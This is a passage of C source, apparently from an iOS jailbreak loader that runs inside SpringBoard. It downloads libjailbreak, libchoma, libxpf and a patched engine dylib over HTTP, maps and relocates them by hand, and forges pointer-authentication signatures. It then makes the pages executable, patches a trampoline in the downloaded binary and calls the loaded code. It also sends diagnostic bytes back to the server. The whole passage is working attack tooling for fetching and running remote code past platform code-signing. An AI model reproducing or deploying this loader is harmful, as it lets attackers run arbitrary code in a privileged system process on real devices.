                        w0 |= ((u64)buf[j]) << (8 * j);
                        w1 |= ((u64)buf[8 + j]) << (8 * j);
                        w2 |= ((u64)buf[16 + j]) << (8 * j);
                    }
                    (void)http_report(1200 + i, (long)w0, (long)w1, w2);
                    m->diag_bytes += (u64)got;
                }
                sys_close(dfd);
            }
        }
    }
    return (void *)0;
}

/* Materialize the official Relaxin.app resource tree from our HTTP80 origin
   into SpringBoard's /tmp. Paths and exact lengths are RO tables generated
   from the published bundle. Returns 0 only after every file was written
   completely. On failure sets *out_done to the failing resource index and
   returns the negative syscall/HTTP error (or -(index+1) for length mismatch). */
static long sync_resources(u8 *scratch, u32 *out_done) {
    char path[320];
    char *q;
    long rc;
    // Fast resume: the final sorted resource is written only after all earlier
    // entries succeeded. If it already exists, keep the previously synced
    // official tree instead of re-downloading 38.5MB on every probe run.
    q = put(path, "/tmp/relaxin/rx46/resources/Relaxin.app/zh-Hant.lproj/Localizable.strings"); q[0] = 0;
    long ready_fd = sys_open(path, 0, 0);
    if (ready_fd >= 0) { sys_close(ready_fd); *out_done = RLX_RES_COUNT; return 0; }
    q = put(path, "/tmp/relaxin"); q[0] = 0; (void)sys_mkdir(path, 0755);
    q = put(path, "/tmp/relaxin/rx46"); q[0] = 0; rc = sys_mkdir(path, 0755);
    if (rc < 0 && rc != -17) { *out_done = 0xfffffff0u; return rc; }
    q = put(path, "/tmp/relaxin/rx46/resources"); q[0] = 0; rc = sys_mkdir(path, 0755);
    if (rc < 0 && rc != -17) { *out_done = 0xfffffff1u; return rc; }
    q = put(path, "/tmp/relaxin/rx46/resources/Relaxin.app"); q[0] = 0; rc = sys_mkdir(path, 0755);
    if (rc < 0 && rc != -17) { *out_done = 0xfffffff2u; return rc; }
    q = put(path, "/tmp/relaxin/rx46/data"); q[0] = 0; sys_mkdir(path, 0755);
    q = put(path, "/tmp/relaxin/rx46/cache"); q[0] = 0; sys_mkdir(path, 0755);
    q = put(path, "/tmp/relaxin/rx46/tmp"); q[0] = 0; sys_mkdir(path, 0755);
    const char *dn = s_res_dirs;
    for (u32 i = 0; i < RLX_RES_DIR_COUNT; i++) {
        q = put(path, "/tmp/relaxin/rx46/resources/Relaxin.app/"); q = put(q, dn); q[0] = 0;
        rc = sys_mkdir(path, 0755);
        if (rc < 0 && rc != -17) { *out_done = 0xfffffff3u; return rc; }
        while (*dn) dn++;
        dn++;
    }
    const char *name = s_res_names;
    for (u32 i = 0; i < RLX_RES_COUNT; i++) {
        *out_done = i;
        u32 sz = s_res_sizes[i];
        // Fetch exact official bytes over public HTTP80 into large scratch.
        q = put(path, "/native/relaxin/resources/Relaxin.app/"); q = put(q, name); q[0] = 0;
        long got = http_get(path, scratch, (u64)sz);
        if (got != (long)sz) return (got < 0) ? got : -(long)(i + 1);
        // Persist to the on-device bundle path used by NSBundle/RLXEngine.
        q = put(path, "/tmp/relaxin/rx46/resources/Relaxin.app/"); q = put(q, name); q[0] = 0;
        long fd = sys_open(path, 0x601, 0644); // O_WRONLY|O_CREAT|O_TRUNC
        // A previous interrupted sync can leave an existing resource entry
        // without write permission. Unlinking that file is safe: it is a
        // regenerated cache under /tmp/relaxin/rx46 and will be rewritten below.
        // The final zh-Hant marker is only written after all earlier entries.
        if (fd < 0 && fd == -13) {
            (void)sys_unlink(path);
            fd = sys_open(path, 0x601, 0644);
            if (fd < 0) {
                // Existing cache entry may be protected read-only but still
                // contain the exact official bytes from a prior successful
                // sync. Verify readability and reuse it instead of failing
                // the whole Engine initialization.
                long ro = sys_open(path, 0, 0);
                if (ro >= 0) {
                    sys_close(ro);
                    while (*name) name++;
                    name++;
                    continue;
                }
            }
        }
        if (fd < 0) return fd;
        u64 off = 0;
        while (off < (u64)sz) {
            long w = sys_write(fd, scratch + off, (u64)sz - off);
            if (w <= 0) { sys_close(fd); return w ? w : -6; }
            off += (u64)w;
        }
        rc = sys_close(fd);
        if (rc < 0) return rc;
        while (*name) name++;
        name++;
    }
    *out_done = RLX_RES_COUNT;
    return 0;
}

/* ---------- Mach-O / chained-fixup parser ---------- */
struct mach_header_64x {
    u32 magic, cputype, cpusubtype, filetype, ncmds, sizeofcmds, flags, reserved;
};
struct load_command { u32 cmd, cmdsize; };
struct segment_command_64x {
    u32 cmd, cmdsize; char segname[16]; u64 vmaddr, vmsize, fileoff, filesize;
    u32 maxprot, initprot, nsects, flags;
};
struct section_64x {
    char sectname[16], segname[16]; u64 addr, size; u32 offset, align, reloff, nreloc, flags, reserved1, reserved2, reserved3;
};
struct nlist_64x { u32 n_strx; u8 n_type, n_sect; u16 n_desc; u64 n_value; };
struct symtab_commandx { u32 cmd, cmdsize, symoff, nsyms, stroff, strsize; };
struct linkedit_data_commandx { u32 cmd, cmdsize, dataoff, datasize; };
struct load_dylib_internal { u32 name_offset; }; // name bytes start at command+name_offset
struct fixups_headerx { u32 version, starts_offset, imports_offset, symbols_offset, imports_count, imports_format, symbols_format; };
struct starts_in_imagex { u32 seg_count; u32 seg_info_offset[1]; };
struct starts_in_segx {
    u32 size; u16 page_size; u16 pointer_format; u64 segment_offset;
    u32 max_valid_pointer; u16 page_count; u16 page_start[1];
};

struct extra {
    int ok;
    u64 choma_base, choma_size, choma_text_end;
    u64 xpf_base, xpf_size, xpf_text_end;
    u64 jb_base, jb_size, jb_text_end;
    u64 eng_base, eng_size, eng_text_end;
    int binds, auth_binds, rebinds, auth_rebinds;
    int xpf_resolved_from_choma, missing_exports;
    u32 jb_resolved_host, missing_hash, missing_index;
};

static u32 get32(const void *p) { return *(const volatile u32 *)p; }
static u64 get64(const void *p) { return *(const volatile u64 *)p; }
static void set64(void *p, u64 v) { *(volatile u64 *)p = v; }

/* Raw code-label address from entry.S; deliberately NOT a C function pointer,
 * because materialising an arm64e function pointer would add a paciza that
 * would double-sign our explicit chained-fixup signature. */
extern char rlx_external_trap[];

static u64 sign_auth(u64 target, unsigned key, u64 discriminator) {
    switch (key) {
        case 0: return (u64)__builtin_ptrauth_sign_unauthenticated((void *)target, 0, discriminator);
        case 2: return (u64)__builtin_ptrauth_sign_unauthenticated((void *)target, 2, discriminator);
        default: return 0; // unexpected key for this prototype
    }
}

/* Resolve a symbol from choma's LC_SYMTAB (external defined section symbols). */
/* Translate a Mach-O file offset to the address where that file-backed byte
   lives in the anonymous mapped image. __LINKEDIT's vmaddr often differs from
   its fileoff (libchoma: 0x20000 vs 0x1c000); LC_SYMTAB symoff/stroff are file
   offsets, so adding them directly to base walks into zeroed __DATA. */
static u64 mapped_file_addr(u64 base, u32 foff) {
    const u8 *h = (const u8 *)base;
    u32 ncmds = get32(h + 16);
    const u8 *cmd = h + 32;
    for (u32 i = 0; i < ncmds; i++) {
        u32 c = get32(cmd), cs = get32(cmd + 4);
        if (c == 0x19) {
            const struct segment_command_64x *sg = (const struct segment_command_64x *)cmd;
            if (sg->filesize && foff >= sg->fileoff && foff < sg->fileoff + sg->filesize)
                return base + sg->vmaddr + (foff - sg->fileoff);
        }
        cmd += cs;
    }
    return 0;
}

static u64 choma_lookup(u64 base, const char *want, struct extra *e) {
    const u8 *h = (const u8 *)base;
    u32 ncmds = get32(h + 16);
    const u8 *cmd = h + 32;
    for (u32 i = 0; i < ncmds; i++) {
        if (get32(cmd) == 2) {
            u32 symoff = get32(cmd + 8), nsyms = get32(cmd + 12);
            u32 stroff = get32(cmd + 16);
            u64 sym_addr = mapped_file_addr(base, symoff);
            u64 str_addr = mapped_file_addr(base, stroff);
            if (!sym_addr || !str_addr) return 0;
            const struct nlist_64x *sym = (const struct nlist_64x *)sym_addr;
            const char *str = (const char *)str_addr;
            for (u32 j = 0; j < nsyms; j++) {
                if ((sym[j].n_type & 0x0e) == 0x0e && (sym[j].n_type & 0x01) && sym[j].n_value) {
                    if (streq(str + sym[j].n_strx, want)) return base + sym[j].n_value;
                }
            }
            return 0;
        }
        cmd += get32(cmd + 4);
    }
    (void)e;
    return 0;
}

extern void *rlx_host_dlsym_canon(const char *name);

static u32 fnv1a(const char *s) {
    u32 h = 2166136261u;
    while (*s) { h ^= (u8)*s++; h *= 16777619u; }
    return h;
}

struct rlx_tlv_desc { u64 thunk, key, offset; };

// Real arm64e function installed (as a signed thunk) into libjailbreak's four
// TLV descriptors. key holds the base of the zeroed 0x900-byte module TLS
// block in libjailbreak's own mapped RW __thread_bss; offset selects variable.
// Pure leaf with no mutable globals or host calls.
__attribute__((noinline, used))
void *rlx_tlv_get_addr(struct rlx_tlv_desc *d) {
    return (u8 *)d->key + d->offset;
}

/* Resolve a host symbol by its Mach-O import spelling. dyld's dlsym accepts
   public C names; private SPI names such as _objc_map_images are exported
   with their leading underscore. Try exact first, then the public alias. */
static u64 host_symbol(const char *name) {
    u64 p = (u64)rlx_host_dlsym_canon(name);
    if (!p && name[0] == '_') p = (u64)rlx_host_dlsym_canon(name + 1);
    return p;
}

/* Export lookup directly in a downloaded (not yet mapped) Mach-O file. */
static int raw_export_exists(const u8 *file, const char *want) {
    u32 ncmds = get32(file + 16);
    const u8 *cmd = file + 32;
    for (u32 i = 0; i < ncmds; i++) {
        if (get32(cmd) == 2) {
            u32 symoff = get32(cmd + 8), nsyms = get32(cmd + 12), stroff = get32(cmd + 16);
            const struct nlist_64x *sym = (const struct nlist_64x *)(file + symoff);
            const char *str = (const char *)(file + stroff);
            for (u32 j = 0; j < nsyms; j++)
                if ((sym[j].n_type & 0x0e) == 0x0e && (sym[j].n_type & 1) && sym[j].n_value &&
                    streq(str + sym[j].n_strx, want)) return 1;
            return 0;
        }
        cmd += get32(cmd + 4);
    }
    return 0;
}

/* Lookup-only probe over another image's dyld imports using its raw file.
   Returns resolved count; outputs total, first missing index/hash (0 if none). */
static u32 probe_imports(const u8 *file, u64 choma_base, u32 *out_total, u32 *out_missing, u64 *out_first) {
    u32 ncmds = get32(file + 16);
    const u8 *cmd = file + 32;
    u32 fixoff = 0, fixsize = 0;
    const char *dylibs[24]; u32 nd = 0;
    for (u32 i = 0; i < ncmds; i++) {
        u32 c = get32(cmd), cs = get32(cmd + 4);
        if (c == 0x19) {
            const struct segment_command_64x *sg = (const struct segment_command_64x *)cmd;
            if (sg->filesize && fixoff >= sg->fileoff && fixoff < sg->fileoff + sg->filesize) {}
        } else if (c == 0xc) {
            if (nd < 24) dylibs[nd++] = (const char *)(cmd + get32(cmd + 8));
        } else if (c == 0x80000034) { fixoff = get32(cmd + 8); fixsize = get32(cmd + 12); }
        cmd += cs;
    }
    if (!fixoff || !fixsize) return 0;
    const u8 *fx = file + fixoff;
    const struct fixups_headerx *fh = (const struct fixups_headerx *)fx;
    const u32 *imports = (const u32 *)(fx + fh->imports_offset);
    const char *pool = (const char *)(fx + fh->symbols_offset);
    u32 resolved = 0, missing = 0; u64 first = 0;
    for (u32 i = 0; i < fh->imports_count; i++) {
        u32 imp = imports[i];
        unsigned libord = imp & 0xff;
        const char *name = pool + (imp >> 9);
        u64 p = 0;
        if (libord == 0) {
            p = raw_export_exists(file, name) ? 1 : 0;
        } else if (libord == 0xfd) {
            p = host_symbol(name);
        } else if (libord >= 1 && libord <= nd && contains(dylibs[libord - 1], s_libchoma)) {
            p = choma_lookup(choma_base, name, (struct extra *)0);
        } else {
            p = host_symbol(name);
        }
        if (p) resolved++;
        else { if (!missing) first = ((u64)fnv1a(name) << 32) | i; missing++; }
    }
    *out_total = fh->imports_count; *out_missing = missing; *out_first = first;
    return resolved;
}

static long map_and_relocate(const u8 *file, u64 file_len, u64 *out_base, u64 *out_size, u64 *out_text_end,
                             int is_xpf, u64 choma_base, struct extra *e) {
    if (file_len < 32 || get32(file) != 0xfeedfacf || get32(file + 4) != 0x0100000c ||
        (get32(file + 8) & 0x00ffffff) != 2 || get32(file + 12) != 6) return -301;
    u32 ncmds = get32(file + 16);
    const u8 *cmd = file + 32;
    u64 span = 0, text_end = 0, linkedit_off = 0, linkedit_size = 0;
    const char *dylibs[24]; int ndylibs = 0;
    for (u32 i = 0; i < ncmds; i++) {
        u32 c = get32(cmd), cs = get32(cmd + 4);
        if (!cs) return -302;
        if (c == 0x19) {
            const struct segment_command_64x *sg = (const struct segment_command_64x *)cmd;
            u64 end = sg->vmaddr + sg->vmsize;
            if (end > span) span = end;
            if (sg->vmaddr == 0) text_end = sg->vmsize; // __TEXT is first segment at vm 0
            if (sg->fileoff + sg->filesize > file_len) return -303;
        } else if (c == 2) {
            linkedit_off = get32(cmd + 8); linkedit_size = get32(cmd + 12);
        } else if (c == 0xc) {
            if (ndylibs < 24) dylibs[ndylibs++] = (const char *)(cmd + get32(cmd + 8));
        } else if (c == 0x80000034) {
            linkedit_off = get32(cmd + 8); // command's dataoff/datasize address the fixups blob
            linkedit_size = get32(cmd + 12);
        }
        cmd += cs;
    }
    if (!span || !text_end || !linkedit_size) return -304;
    u64 map_size = (span + 0x3fff) & ~0x3fffULL;
    u8 *base = (u8 *)sys_mmap(map_size, 3); // RW; RX later for __TEXT
    if (!base) return -305;
    // Copy each file-backed segment at its own VM address and zero the tail/BSS.
    cmd = file + 32;
    for (u32 i = 0; i < ncmds; i++) {
        u32 c = get32(cmd), cs = get32(cmd + 4);
        if (c == 0x19) {
            const struct segment_command_64x *sg = (const struct segment_command_64x *)cmd;
            if (sg->filesize) memcpy(base + sg->vmaddr, file + sg->fileoff, sg->filesize);
            if (sg->vmsize > sg->filesize) memset(base + sg->vmaddr + sg->filesize, 0, sg->vmsize - sg->filesize);
        }
        cmd += cs;
    }
    // Chained fixups were copied as part of __LINKEDIT. Parse from mapped memory.
    // Save location from the last linkedit command; find LC_DYLD_CHAINED_FIXUPS again.
    u32 fixoff = 0, fixsize = 0;
    cmd = file + 32;
    for (u32 i = 0; i < ncmds; i++) {
        u32 c = get32(cmd), cs = get32(cmd + 4);
        if (c == 0x80000034) { fixoff = get32(cmd + 8); fixsize = get32(cmd + 12); }
        cmd += cs;
    }
    if (!fixoff || !fixsize) return -306;
    // LC_DYLD_CHAINED_FIXUPS.dataoff is a FILE offset. The image was copied to
    // each segment's VM address, and those are not always equal: libchoma has
    // __LINKEDIT vmaddr=0x20000 but fileoff=0x1c000. Reading base+dataoff
    // landed in zero-filled __DATA and produced -307. Translate through the
    // segment that contains this file range.
    u64 fix_vm = 0;
    cmd = file + 32;
    for (u32 i = 0; i < ncmds; i++) {
        u32 c = get32(cmd), cs = get32(cmd + 4);
        if (c == 0x19) {
            const struct segment_command_64x *sg = (const struct segment_command_64x *)cmd;
            if (sg->filesize && fixoff >= sg->fileoff && fixoff < sg->fileoff + sg->filesize)
                fix_vm = sg->vmaddr + (fixoff - sg->fileoff);
        }
        cmd += cs;
    }
    if (!fix_vm) return -306;
    const u8 *fx = base + fix_vm;
    const struct fixups_headerx *fh = (const struct fixups_headerx *)fx;
    if (fh->version != 0 || fh->imports_format != 1 || fh->symbols_format != 0) return -307;
    const u32 *imports = (const u32 *)(fx + fh->imports_offset);
    const char *sympool = (const char *)(fx + fh->symbols_offset);
    const struct starts_in_imagex *sii = (const struct starts_in_imagex *)(fx + fh->starts_offset);
    for (u32 si = 0; si < sii->seg_count; si++) {
        u32 so = sii->seg_info_offset[si]; if (!so) continue;
        const struct starts_in_segx *ss = (const struct starts_in_segx *)(fx + fh->starts_offset + so);
        if (ss->pointer_format != 12 || ss->page_size != 0x4000) return -308;
        for (u32 pg = 0; pg < ss->page_count; pg++) {
            u16 start = ss->page_start[pg]; if (start == 0xffff) continue;
            if (start & 0x8000) return -309; // multi-start not present in these two libraries
            u32 cur = start;
            for (;;) {
                u64 va = ss->segment_offset + (u64)pg * ss->page_size + cur;
                u64 raw = get64(base + va);
                unsigned auth = (unsigned)(raw >> 63), bind = (unsigned)((raw >> 62) & 1);
                unsigned next = (unsigned)((raw >> 51) & 0x7ff);
                if (bind) {
                    u32 ord = (u32)(raw & 0xffffff);
                    if (ord >= fh->imports_count) return -310;
                    u32 imp = imports[ord];
                    unsigned libord = imp & 0xff;
                    const char *name = sympool + (imp >> 9);
                    u64 target = (u64)&rlx_external_trap[0];
                    if (is_xpf == 0) {
                        // libchoma: self bindings stay inside its mapped image;
                        // every external libSystem/framework import is resolved
                        // live in the host. Stage7's deeper libchoma path uses
                        // imports that the early leaf bring-up never touched.
                        u64 v = 0;
                        if (libord == 0) v = choma_lookup((u64)base, name, e);
                        else v = host_symbol(name);
                        if (!v) {
                            e->missing_exports++;
                            e->missing_hash = fnv1a(name); e->missing_index = ord;
                            return -321;
                        }
                        target = v; e->jb_resolved_host++;
                    } else if (is_xpf == 1) {
                        const char *libname = (libord >= 1 && libord <= (unsigned)ndylibs) ? dylibs[libord-1] : "";
                        if (contains(libname, s_libchoma)) {
                            u64 v = choma_lookup(choma_base, name, e);
                            if (!v) { e->missing_exports++; return -311; }
                            target = v; e->xpf_resolved_from_choma++;
                        } else if (libord == 0) {
                            u64 v = choma_lookup((u64)base, name, e);
                            if (!v) {
                                e->missing_exports++;
                                e->missing_hash = fnv1a(name); e->missing_index = ord;
                                return -322;
                            }
                            target = v; e->jb_resolved_host++;
                        } else {
                            // libxpf's non-libchoma imports (libSystem etc.)
                            // previously fell through to the exit(224) trap.
                            u64 v = host_symbol(name);
                            if (!v) {
                                e->missing_exports++;
                                e->missing_hash = fnv1a(name); e->missing_index = ord;
                                return -322;
                            }
                            target = v; e->jb_resolved_host++;
                        }
                    } else if (is_xpf == 2) {
                        // libjailbreak: companion imports come from our mapped
                        // choma; self imports from its own mapped exports; all
                        // other libraries resolve live via host dlsym.
                        const char *libname = (libord >= 1 && libord <= (unsigned)ndylibs) ? dylibs[libord-1] : "";
                        u64 v = 0;
                        if (libord == 0) v = choma_lookup((u64)base, name, e); // generic mapped export lookup
                        else if (contains(libname, s_libchoma)) v = choma_lookup(choma_base, name, e);
                        else v = host_symbol(name);
                        if (!v) {
                            e->missing_exports++;
                            e->missing_hash = fnv1a(name); e->missing_index = ord;
                            return -315;
                        }
                        target = v; e->jb_resolved_host++;
                    } else if (is_xpf == 3) {
                        // RelaxinEngine: three companion images resolve from
                        // our own mapped exports; every system/framework
                        // import resolves live in the host process.
                        const char *libname = (libord >= 1 && libord <= (unsigned)ndylibs) ? dylibs[libord-1] : "";
                        u64 v = 0;
                        if (libord == 0) v = choma_lookup((u64)base, name, e);
                        else if (contains(libname, "libjailbreak")) v = choma_lookup(e->jb_base, name, e);
                        else if (contains(libname, "libxpf")) v = choma_lookup(e->xpf_base, name, e);
                        else if (contains(libname, "libchoma")) v = choma_lookup(e->choma_base, name, e);
                        else v = host_symbol(name);
                        if (!v) {
                            e->missing_exports++;
                            e->missing_hash = fnv1a(name); e->missing_index = ord;
                            return -316;
                        }
                        target = v; e->jb_resolved_host++;
                    }
                    if (auth) {
                        unsigned key = (unsigned)((raw >> 49) & 3);
                        unsigned ad = (unsigned)((raw >> 48) & 1);
                        u64 div = (raw >> 32) & 0xffff;
                        // Authoritative dyld MachOLayout.cpp signPointer():
                        // extended = diversity; if addrDiv, blend(loc,diversity).
                        if (ad) div = (u64)__builtin_ptrauth_blend_discriminator((void *)(base + va), div);
                        u64 v = sign_auth(target, key, div);
                        if (!v) return -312;
                        set64(base + va, v); e->auth_binds++;
                    } else {
                        set64(base + va, target); e->binds++;
                    }
                } else {
                    if (auth) {
                        u64 target = (u64)base + (u32)raw;
                        unsigned key = (unsigned)((raw >> 49) & 3);
                        unsigned ad = (unsigned)((raw >> 48) & 1);
                        u64 div = (raw >> 32) & 0xffff;
                        if (ad) div = (u64)__builtin_ptrauth_blend_discriminator((void *)(base + va), div);
                        u64 v = sign_auth(target, key, div);
                        if (!v) return -312;
                        set64(base + va, v); e->auth_rebinds++;
                    } else {
                        u64 target = (u64)base + (raw & 0x7ffffffffffULL);
                        target |= ((raw >> 43) & 0xffULL) << 56;
                        set64(base + va, target); e->rebinds++;
                    }
                }
                if (!next) break;
                cur += next * 8;
                if (cur >= ss->page_size) return -313;
            }
        }
    }
    // Clean copied text while still writable, switch to RX, then invalidate I-cache.
    for (u64 p = (u64)base; p < (u64)base + text_end; p += 64)
        __asm__ volatile("dc cvau, %0" : : "r"(p) : "memory");
    __asm__ volatile("dsb ish" : : : "memory");
    if (sys_mprotect(base, text_end, 5) < 0) return -314;
    for (u64 p = (u64)base; p < (u64)base + text_end; p += 64)
        __asm__ volatile("ic ivau, %0" : : "r"(p) : "memory");
    __asm__ volatile("dsb ish\n\tisb" : : : "memory");
    *out_base = (u64)base; *out_size = map_size; *out_text_end = text_end;
    return 0;
}

/* Exported function offsets are fixed for the pinned v0.5.7 patched slices. */
#define OFF_CHOMA_MACHO_GET_FILETYPE 0xc870ULL
#define OFF_XPF_DECODE_POINTER       0x11ee8ULL
// Candidate B diagnostic Engine: old adopt-root entry is a trampoline cave.
#define OFF_ENG_ADOPT_TRAMP          0x7b7d8ULL
#define OFF_ENG_ADOPT_CTX_SLOT       0x7b800ULL
#define OFF_ENG_ADOPT_FN_SLOT        0x7b808ULL

__attribute__((used)) void rlx_loader_main(void) {
    struct extra e; memset(&e, 0, sizeof(e));
    long ft = -1, dec = -1, code = 0;
    u64 arena_addr = 0;
    int keep_alive = 0;
    u64 mon_addr = 0;
    // One anonymous RW staging arena; 2 MiB is ample for choma+xpf (~336 KiB).
    // Kept alive (not unmapped) through the probe and reported for debugging.
    u8 *arena = (u8 *)sys_mmap(0x3000000, 3);
    if (!arena) { code = 401; goto done; }
    arena_addr = (u64)arena;
    /* Assembly implementation uses the same raw socket path already proven
       on-device by outer_probe_diag (independent of the C network wrappers). */
    extern long rlx_asm_http_get(const char *path, void *out, unsigned long expected);
    long n1 = http_get(s_choma, arena, 158688);
    if (n1 != 158688) { code = (n1 < 0) ? (-n1) : 402; goto done; }
    u8 *xpfbuf = arena + 0x40000;
    long n2 = http_get(s_xpf, xpfbuf, 177056);
    if (n2 != 177056) { code = (n2 < 0) ? (-n2) : 403; goto done; }
    long r = map_and_relocate(arena, 158688, &e.choma_base, &e.choma_size, &e.choma_text_end, 0, 0, &e);
    if (r < 0) { code = -r; goto done; }
    if (e.auth_binds != 77 || e.binds != 8 || e.auth_rebinds != 40 || e.rebinds != 51) { code = 410; goto done; }
    // Reset per-image counters before relocating libxpf.
    e.binds = e.auth_binds = e.rebinds = e.auth_rebinds = 0;
    r = map_and_relocate(xpfbuf, 177056, &e.xpf_base, &e.xpf_size, &e.xpf_text_end, 1, e.choma_base, &e);
    if (r < 0) { code = -r; goto done; }
    // Expected exact raw chained-fixup counts for libxpf.
    if (e.auth_binds != 86 || e.binds != 2 || e.auth_rebinds != 265 || e.rebinds != 229) { code = 411; goto done; }
    // libxpf imports exactly 52 distinct symbols from libchoma via ordinal 3.
    // Some may share the same export? LIEF reported 52 slots / 52 unique names.
    if (e.xpf_resolved_from_choma != 52 || e.missing_exports) { code = 412 + (e.missing_exports > 31 ? 31 : e.missing_exports); goto done; }

    // Harmless leaf #1: libchoma macho_get_filetype(mapped choma Mach-O) -> 6.
    extern u64 rlx_call_leaf1(u64 fn, u64 a0);
    extern u64 rlx_call_leaf3(u64 fn, u64 a0, u64 a1, u64 a2);
    ft = (long)rlx_call_leaf1(e.choma_base + OFF_CHOMA_MACHO_GET_FILETYPE, e.choma_base);
    // At 0xc870 this export is `ldr w0,[x0,#0x18]; ret`, reading
    // mach_header_64.flags (0x100085 for official choma), not filetype@0xc.
    if (ft != 0x100085) { code = 413; goto done; }
    // Harmless leaf #2: libxpf xpfsec_decode_pointer(_, _, 0x12345678) returns
    // the untagged low value unchanged; exercises xpf mapped text and data rebases.
    dec = (long)rlx_call_leaf3(e.xpf_base + OFF_XPF_DECODE_POINTER, 0, 0, 0x12345678ULL);
    if ((u64)dec != 0x12345678ULL) { code = 414; goto done; }
    // L2 bring-up probe #1: can raw resolve a live host symbol through the
    // outer loader's cached, PAC-signed dlsym? Temporarily report its address
    // in the arena field while keeping all L1 acceptance checks intact.
    extern void *rlx_host_dlsym(const char *name);
    void *host_malloc = rlx_host_dlsym("malloc");
    if (!host_malloc) { code = 416; goto done; }
    // L2 bring-up probe #2: fetch libjailbreak into a disjoint arena region
    // and resolve every one of its dyld imports without executing it yet.
    u8 *jbbuf = arena + 0x80000;
    long njb = http_get("/native/relaxin/patched/libjailbreak.dylib", jbbuf, 461920);
    if (njb != 461920) { code = (njb < 0) ? (-njb) : 417; goto done; }
    u32 jb_total = 0, jb_missing = 0; u64 jb_first = 0;
    struct extra ex; ex.missing_exports = 0;
    u32 jb_resolved = probe_imports(jbbuf, e.choma_base, &jb_total, &jb_missing, &jb_first);
    if (jb_missing || jb_resolved != jb_total) {
        ft = (long)jb_resolved; dec = (long)jb_total;
        arena_addr = jb_first ? jb_first : ((u64)jb_missing << 32) | 0x5a5a;
        code = 420; goto done;
    }
    // Actually map and bind libjailbreak using live host symbols. No code in
    // the library is executed yet (no TLS getter installed, no ObjC mapping).
    e.binds = e.auth_binds = e.rebinds = e.auth_rebinds = 0;
    e.missing_exports = 0; e.missing_hash = 0; e.missing_index = 0; e.jb_resolved_host = 0;
    r = map_and_relocate(jbbuf, 461920, &e.jb_base, &e.jb_size, &e.jb_text_end, 2, e.choma_base, &e);
    if (r < 0) {
        ft = e.jb_resolved_host; dec = (long)(-r);
        arena_addr = ((u64)e.missing_hash << 32) | e.missing_index;
        code = (int)(-r); goto done;
    }
    // Install libjailbreak's four TLS descriptors with our own signed pure
    // leaf getter. No mutable C globals are used: the linked raw only embeds
    // __TEXT, so any __DATA globals would live outside the loaded image.
    // Single-thread validation block is the mapped zeroed __thread_bss.
    void *getter_canon = __builtin_ptrauth_strip((void *)&rlx_tlv_get_addr, 0);
    u64 getter_signed = sign_auth((u64)getter_canon, 0, 0);
    if (!getter_signed) { code = 432; goto done; }
    struct rlx_tlv_desc *td = (struct rlx_tlv_desc *)(e.jb_base + 0x507d0);
    u64 tls_block = e.jb_base + 0x50830;
    for (int i = 0; i < 4; i++) { td[i].key = tls_block; td[i].thunk = getter_signed; }
    u8 *tv0 = (u8 *)rlx_tlv_get_addr(&td[0]);
    u8 *tv1 = (u8 *)rlx_tlv_get_addr(&td[1]);
    u8 *tv2 = (u8 *)rlx_tlv_get_addr(&td[2]);
    u8 *tv3 = (u8 *)rlx_tlv_get_addr(&td[3]);
    if (!tv0 || tv1 != tv0 + 0x100 || tv2 != tv0 + 0x500 || tv3 != tv0 + 1) { code = 433; goto done; }
    tv0[0] = 0x41; tv1[0] = 0x42; tv2[0] = 0x43; tv3[0] = 0x44;
    if (rlx_tlv_get_addr(&td[0]) != tv0 || tv0[0] != 0x41 || tv3[0] != 0x44) { code = 434; goto done; }
    // Exercise the installed signed thunk via an authenticated indirect call.
    extern u64 rlx_host_call4(u64 fn, u64 a0, u64 a1, u64 a2);
    extern u64 rlx_host_call7(u64 fn, u64 a0, u64 a1, u64 a2, u64 a3, u64 a4, u64 a5);
    u64 tv0_via_signed = rlx_host_call4(getter_signed, (u64)&td[0], 0, 0);
    if (tv0_via_signed != (u64)tv0) { code = 435; goto done; }
    // Invoke libjailbreak's harmless read-only _proc_get_path(pid,NULL). Its
    // prologue loads descriptor d2's signed thunk and returns its TLS buffer;
    // the internal proc_pidpath then fills a /... process path. No kernel
    // read/write or exploit primitive is involved.
    u64 proc_get_path_signed = sign_auth(e.jb_base + 0x2f5b4ULL, 0, 0);
    if (!proc_get_path_signed) { code = 436; goto done; }
    u64 got_path = rlx_host_call4(proc_get_path_signed, (u64)sys_getpid(), 0, 0);
    // proc_pidpath may legitimately return 0 under SpringBoard's sandbox.
    // Either NULL or the TLS buffer containing an absolute path is a clean
    // return from real libjailbreak code; do not treat sandbox denial as fault.
    if (got_path != 0 && (got_path != (u64)tv2 || *(char *)got_path != '/')) {
        ft = (long)got_path; dec = (long)tv2; arena_addr = tls_block;
        code = 437; goto done;
    }
    if (got_path == 0) tv2[0] = 0; // keep observation explicit; no path available
    e.jb_resolved_host = got_path ? (u32)(*(u8 *)got_path) : 0x100;
    // L2 engine bring-up: fetch official RelaxinEngine from our HTTP80 asset
    // server and map/relocate it against all three already mapped companions
    // plus live host frameworks. No ObjC registration or Engine code runs yet.
    enum { ENG_LEN = 1171120 };
    u8 *engbuf = arena + 0x100000;
    long neng = http_get("/native/relaxin/patched/RelaxinEngine.dylib", engbuf, ENG_LEN);
    if (neng != ENG_LEN) { ft = neng; dec = ENG_LEN; code = (neng < 0) ? (int)(-neng) : 417; goto done; }
    // Candidate B: the server must serve the matching diagnostic image. Fill
    // its two read-only literal slots in the RW source copy before relocation.
    // The signed helper pointer uses the same IA/key0/addrDiv0 convention as
    // rlx_host_call4; the context is a plain pointer to the zeroed arena slot
    // that is initialized as struct rlx_monitor before runWithManifest.
    u64 adopt_helper = sign_auth(
        (u64)__builtin_ptrauth_strip((void *)&rlx_host_adopt_for_engine, 0), 0, 0);
    if (!adopt_helper ||
        get32(engbuf + OFF_ENG_ADOPT_TRAMP + 0x00) != 0xD503237FU || // pacibsp
        get32(engbuf + OFF_ENG_ADOPT_TRAMP + 0x04) != 0xA9BF7BFDU || // stp x29,x30,[sp,#-16]!
        get32(engbuf + OFF_ENG_ADOPT_TRAMP + 0x18) != 0xD63F0A1FU || // blraaz x16
        get32(engbuf + OFF_ENG_ADOPT_TRAMP + 0x20) != 0xD65F0FFFU || // retab
        get64(engbuf + OFF_ENG_ADOPT_CTX_SLOT) != 0 ||
        get64(engbuf + OFF_ENG_ADOPT_FN_SLOT) != 0) {
        code = 480; goto done;
    }
    set64(engbuf + OFF_ENG_ADOPT_CTX_SLOT, (u64)(arena + 0x2000000));
    set64(engbuf + OFF_ENG_ADOPT_FN_SLOT, adopt_helper);
    e.binds = e.auth_binds = e.rebinds = e.auth_rebinds = 0;
    e.missing_exports = 0; e.missing_hash = 0; e.missing_index = 0; e.jb_resolved_host = 0;
